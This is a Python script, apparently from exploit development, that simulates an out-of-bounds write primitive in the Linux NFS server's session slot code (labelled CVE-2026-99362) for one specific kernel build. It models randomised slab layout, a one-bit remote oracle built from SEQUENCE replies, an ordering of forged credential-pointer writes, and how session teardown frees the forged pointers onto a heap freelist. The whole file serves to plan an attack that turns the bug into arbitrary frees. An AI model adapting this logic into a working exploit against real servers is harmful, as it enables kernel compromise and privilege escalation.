#!/usr/bin/env python3
"""Offline model of the nfsd4_slot -> svc_cred free primitive (CVE-2026-99362).

Models, for kernel 5.10.0-46-cloud-amd64 (CONFIG_SLAB_FREELIST_RANDOM=y):

  * the kmalloc-96 slab page geometry of a session's 84 slots
    (42 objects/page, s->offset == 0x30 is the SLUB freepointer),
  * the "writer slot j0 corrupts the chunk at addr(j0)+0x60" primitive
    (succ() is a per-page random permutation, *not* j0+1),
  * the two-phase forge protocol:
        phase B  discovery, tag len 0  -> 11 bytes into the neighbour
        phase C  final,     tag len 64 -> 75 bytes into the neighbour
    and the 1-bit remote oracle
        SEQUENCE(slot=k, seqid=0, cachethis=0) -> MISORDERED  = untouched
                                                -> FALSE_RETRY = marked
  * the DESTROY free path of nfsd4_put_session_locked(): conn first
    (kmalloc-64), then free_session_slots() walking slots 0..83 ascending,
    then kfree(session); and the per-CPU LIFO kmalloc-64 freelist.

Run:  python3 freemodel_agent.py [--trials N] [--verbose]
"""

import argparse
import random

# ---------------------------------------------------------------- geometry ---
OBJ = 96                     # kmalloc-96 object size
PER_PAGE = 42                # 42 * 96 = 4032 <= 4096
FP = 0x30                    # SLUB freepointer offset for kmalloc-96
NREQ_MAX = 84                # NFSD_MAX_SLOTS_PER_SESSION
SL_CRED = 0x08               # struct nfsd4_slot: svc_cred at +8
CR_GROUP = 0x08              # struct svc_cred: cr_group_info at +0x08
CR_RAW = 0x18
CR_PRIN = 0x20
CR_TARG = 0x28
CR_GSS = 0x30
SL_DATALEN = 0x40
SL_OPCNT = 0x44
SL_FLAGS = 0x46
OOB_BIAS = 7                 # tag[i] -> neighbour+7+i
INIT, CACHED, CACHETHIS = 0x04, 0x08, 0x02


class Page:
    """One kmalloc-96 slab page.  'owners[k]' is the slot index that owns the
    object at offset k*96, or None for a foreign/unknown object."""

    def __init__(self, owners):
        self.owners = owners
        self.idx = {s: k for k, s in enumerate(owners) if s is not None}


class Session:
    def __init__(self, base, mapping, foreign=0, rng=None):
        """base: page base addresses; mapping: list of (page, offset_index)
        per slot index, i.e. the allocation order (== SLUB freelist pop
        order) of the page."""
        self.slots = list(mapping)          # slot -> (page_no, off_idx)
        self.addr = [base[p] + OBJ * k for (p, k) in self.slots]
        self.pages = {}
        for i, (p, k) in enumerate(self.slots):
            self.pages.setdefault(p, {})[k] = i
        # destructor view: which chunk sits at addr+0x60, if it is a slot
        self.succ = [None] * len(self.slots)
        for i, (p, k) in enumerate(self.slots):
            nb = self.pages[p].get(k + 1)
            self.succ[i] = nb           # None => free/foreign object or page tail


def make_session(rng, npages=2, foreign=0.0, base=0xffff888000000000,
                 nslots=NREQ_MAX):
    """Randomised SLUB layout.  foreign = fraction of the objects of each slab
    page that are pre-existing kmalloc-96 users (not our slots).  Our 84
    kzalloc()s still fill every page completely, so with foreign > 0 the
    session needs more pages."""
    base_addrs = [base + 0x1000 * p for p in range(npages + 4)]
    owners = {}
    mapping = []
    slot = 0
    p = 0
    while slot < nslots:
        offsets = list(range(PER_PAGE))
        rng.shuffle(offsets)                            # shuffle_freelist()
        owners[p] = [None] * PER_PAGE
        for k in offsets:                               # allocation order
            if slot >= nslots:
                break
            if foreign and rng.random() < foreign:
                continue                                # not ours: pre-used
            owners[p][k] = slot
            mapping.append((p, k))
            slot += 1
        p += 1
    return Session(base_addrs, mapping, foreign), owners


# ----------------------------------------------------------------- protocol ---
class SlotState:
    __slots__ = ("seqid", "flags", "datalen", "opcnt", "forged", "marked",
                 "target")

    def __init__(self):
        self.seqid = 0
        self.flags = 0
        self.datalen = 0
        self.opcnt = 0
        self.forged = False          # holds a cr_principal (=> freed at destroy)
        self.marked = False          # seqid was zeroed by an OOB write
        self.target = None           # cr_principal written by the final pass


def marker_write(ses, st, w):
    """SEQUENCE(w, cachethis=1, tag len 0).  Reply len 80 -> data_offset 44
    -> sl_datalen 36 -> 25 bytes stay in w's chunk, 11 bytes land at
    neighbour+0, zeroing its sl_seqid (and 3 bytes of cr_uid)."""
    v = ses.succ[w]
    if v is None:
        return None                  # wrote into a free/foreign chunk
    st[v].seqid = 0                  # neighbour+0..3 = 0
    st[v].marked = True
    return v


def full_write(ses, st, w, target):
    """SEQUENCE(w, cachethis=1, tag len 64).  Reply len 100 -> data_offset 0
    -> sl_datalen 100 -> 75 bytes at neighbour+7 .. +0x4A: cr_uid/gid,
    cr_group_info(->0), cr_raw(->0), cr_principal(=target), cr_targ(->0),
    cr_gss(->0), sl_datalen, sl_opcnt, sl_flags."""
    v = ses.succ[w]
    if v is None:
        raise RuntimeError("final write onto a non-slot chunk")
    st[v].forged = True
    st[v].target = target
    st[v].seqid = 0
    return v


def probe(st, k):
    """SEQUENCE(slot=k, seqid=0, cachethis=0), solo compound.
    primed slot: seqid 1 -> 10063 (MISORDERED); marked slot: seqid 0,
    flags INITIALIZED|CACHETHIS -> 10076 (SEQ_FALSE_RETRY)."""
    s = st[k]
    if s.seqid == 0:
        return "FALSE_RETRY"
    return "MISORDERED"


def discover(ses, st, nslots):
    """Phase B: for every slot as writer, emit an L=0 marker then find the
    newly marked slot with the oracle.  Empty delta => succ(w) already marked;
    resolved structurally because succ is a bijection on a fully owned page."""
    order = list(range(nslots))
    known = {}                       # writer -> victim (or "cycle-closed")
    for w in order:
        before = {k for k in order if st[k].seqid == 0}
        v = marker_write(ses, st, w)
        after = {k for k in order if st[k].seqid == 0}
        new = after - before
        if len(new) == 1:
            known[w] = new.pop()
        elif v is None:
            known[w] = "non-slot"
        else:
            known[w] = "cycle-closed"
    # structural resolution: every slot in a fully owned page has exactly one
    # predecessor, so an unresolved writer takes the slot with no predecessor
    resolved = {w: v for w, v in known.items() if isinstance(v, int)}
    preds = set(resolved.values())
    unresolved = [w for w, v in known.items() if v == "cycle-closed"]
    orphans = [k for k in order if k not in preds and k not in unresolved]
    # an orphan is either the head of a page chain or a slot whose
    # predecessor is a non-slot writer / foreign object
    for w in unresolved:
        if orphans:
            resolved[w] = orphans.pop(0)
    return resolved, known


def decompose(succ_map, nodes):
    """Split the (partial) successor graph into chains and cycles.  Returns a
    list of node sequences a1 -> a2 -> ... (in succ direction)."""
    preds = set(succ_map.values())
    seen, seqs = set(), []
    for v in sorted(nodes):
        if v in seen or v in preds:
            continue
        chain, cur = [], v
        while cur is not None and cur not in seen:
            seen.add(cur)
            chain.append(cur)
            cur = succ_map.get(cur)
        seqs.append(chain)
    for v in sorted(nodes):                       # remaining = pure cycles
        if v in seen:
            continue
        chain, cur = [], v
        while cur is not None and cur not in seen:
            seen.add(cur)
            chain.append(cur)
            cur = succ_map.get(cur)
        seqs.append(chain)
    return seqs


def plan(succ_map, nodes, ntarget):
    """Return (write_order, victims).  For each chain/cycle p1->p2->...->pL
    the keystone p1 is never forged; p2..pL are forged by writers p_{L-1}
    ..p_1 in that order, so no writer is ever already forged."""
    order, victims = [], []
    for chain in decompose(succ_map, nodes):
        if len(chain) < 2:
            continue
        victims.extend(chain[1:])
        # writers are a1..a_{L-1}, emitted a_{L-1} .. a1 so that a writer is
        # never already final-forged; aL has no successor and is not a writer
        order.extend(list(reversed(chain[1:-1])) + [chain[0]])
    keep = set(sorted(victims)[:ntarget])
    order = [w for w in order if succ_map.get(w) in keep]
    return order, sorted(keep)


def destroy(st, ses, nslots, nconn=1):
    """Simulate nfsd4_put_session_locked(): del_conns (kmalloc-64 pushes)
    then free_session_slots() ascending (kfree(principal) pushes)."""
    free64 = []
    for _ in range(nconn):                      # nfsd4_del_conns -> kfree(conn)
        free64.append(("conn", None))
    for i in range(nslots):
        s = st[i]
        if s.forged:
            free64.append(("principal", s.target))
    return free64


# -------------------------------------------------------------------- run ----
def trial(seed, foreign=0.0, ntarget=63, verbose=False):
    rng = random.Random(seed)
    ses, owners = make_session(rng, foreign=foreign)
    st = [SlotState() for _ in range(NREQ_MAX)]

    # phase A: prime every slot (cachethis=0, seqid=1) - no OOB write
    for i in range(NREQ_MAX):
        st[i].seqid = 1
        st[i].flags = INIT
        st[i].opcnt = 1

    real_succ = {w: v for w, v in enumerate(ses.succ) if v is not None}
    per_page = {}
    for w, v in real_succ.items():
        per_page.setdefault(ses.slots[w][0], []).append((w, v))

    resolved, known = discover(ses, st, NREQ_MAX)
    bad = {w: (v, real_succ.get(w)) for w, v in resolved.items() if real_succ.get(w) != v}
    nonslot = [w for w, v in known.items() if v == "non-slot"]

    # phase C: pick victims, order writes along the chain (reverse)
    succ_map = {w: v for w, v in resolved.items() if isinstance(v, int)}
    order, victims = plan(succ_map, set(succ_map) | set(succ_map.values()), ntarget)

    # replay the final pass checking the "writer not yet final-forged" rule
    forged = set()
    violations = 0
    targets = {v: 0xffff888000100000 + 0x40 * n for n, v in enumerate(sorted(victims))}
    for w in order:
        if w in forged:                      # would free the target at store time
            violations += 1
        v = ses.succ[w]
        if v is None:
            raise RuntimeError("planned write onto a non-slot chunk")
        full_write(ses, st, w, targets[v])
        forged.add(v)
    unwritten = [v for v in victims if not st[v].forged]

    free64 = destroy(st, ses, NREQ_MAX, nconn=1)
    popped = list(reversed(free64))            # LIFO: last pushed popped first
    pin_order = [v for v in sorted(victims) if st[v].forged]      # ascending

    info = dict(
        seed=seed,
        nslots=len(ses.slots),
        mapping_ok=not bad,
        mapping_errors=len(bad),
        nonslot_writers=nonslot,
        victims=len(victims),
        forged=len(forged),
        unwritten=len(unwritten),
        order_violations=violations,
        pops=len(popped),
        first_pop=popped[0][1] if popped else None,
        expected_first=targets[pin_order[-1]] if pin_order else None,
        last_target_pop=popped[len(pin_order) - 1][1] if pin_order else None,
        conn_position=len(pin_order),
    )
    if verbose:
        print(f"  slot->page/off : {ses.slots[:6]} ...")
        print(f"  succ[0..7]     : {ses.succ[:8]}")
        print(f"  resolved[0..7] : {[resolved.get(i) for i in range(8)]}")
        print(f"  write order    : {order[:10]} ... ({len(order)} writes)")
        print(f"  kmalloc-64 push: {[t for _, t in free64][:4]} ...")
        print(f"  kmalloc-64 pop : {[t for _, t in popped][:4]} ...")
    return info


def naive_trial(seed, ntarget=63):
    """'decreasing j0' as if succ(w) == w+1: write with w = ntarget-1 .. 0."""
    rng = random.Random(seed)
    ses, _ = make_session(rng)
    st = [SlotState() for _ in range(NREQ_MAX)]
    for i in range(NREQ_MAX):
        st[i].seqid = 1
        st[i].flags = INIT
    early, ok = 0, 0
    for w in reversed(range(ntarget)):
        v = ses.succ[w]
        if v is None:
            continue
        if st[w].forged:                 # writer already holds a target
            early += 1                   # store_cache_entry frees it *now*
        full_write(ses, st, w, 0xdead0000 + w)
    return dict(seed=seed, early_frees=early, writes=ntarget)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--trials", type=int, default=200)
    ap.add_argument("--verbose", action="store_true")
    a = ap.parse_args()

    print("=== phase order sanity (one layout, verbose) ===")
    trial(7, verbose=True)

    print("\n=== 200 random slab layouts, 63 targets ===")
    agg = dict(mapping_ok=0, viol=0, unwritten=0, n=0)
    for s in range(a.trials):
        r = trial(s)
        agg["n"] += 1
        agg["mapping_ok"] += r["mapping_ok"]
        agg["viol"] += r["order_violations"]
        agg["unwritten"] += r["unwritten"]
    print("  layouts with exact succ recovery : %d/%d" % (agg["mapping_ok"], agg["n"]))
    print("  ordering-rule violations         : %d" % agg["viol"])
    print("  victims left unwritten           : %d" % agg["unwritten"])

    print("\n=== freelist order (one case) ===")
    r = trial(7)
    print("  victims forged      : %d" % r["forged"])
    print("  kmalloc-64 pops     : %d (63 targets + 1 conn)" % r["pops"])
    print("  1st pop  == target of highest victim index : %s"
          % (r["first_pop"] == r["expected_first"]))
    print("  63rd pop == target of lowest  victim index : %s"
          % (r["last_target_pop"] == 0xffff888000100000))
    print("  conn chunk returned at position %d (last)" % r["conn_position"])

    print("\n=== 'decreasing j0' under FREELIST_RANDOM ===")
    tot = 0
    for s in range(a.trials):
        tot += naive_trial(s)["early_frees"]
    print("  pre-use frees of an already-forged writer (avg/trial): %.2f"
          % (tot / a.trials))

    print("\n=== foreign (non-session) objects sharing the pages ===")
    print("  blind L=0 marker writes that land outside the session:")
    for f in (0.0, 0.02, 0.05, 0.10):
        err = non = 0
        trials = 60
        for s in range(trials):
            r = trial(s, foreign=f)
            err += r["mapping_errors"]
            non += len(r["nonslot_writers"])
        print("    foreign=%.2f/page : mapping errors %d, non-slot successors %5.1f/session"
              % (f, err, non / trials))
    print("  (L=64 writes must never be used for discovery: 75 bytes reach the")
    print("   kmalloc-96 freepointer at chunk+0x30 and would break a free chunk)")


if __name__ == "__main__":
    main()
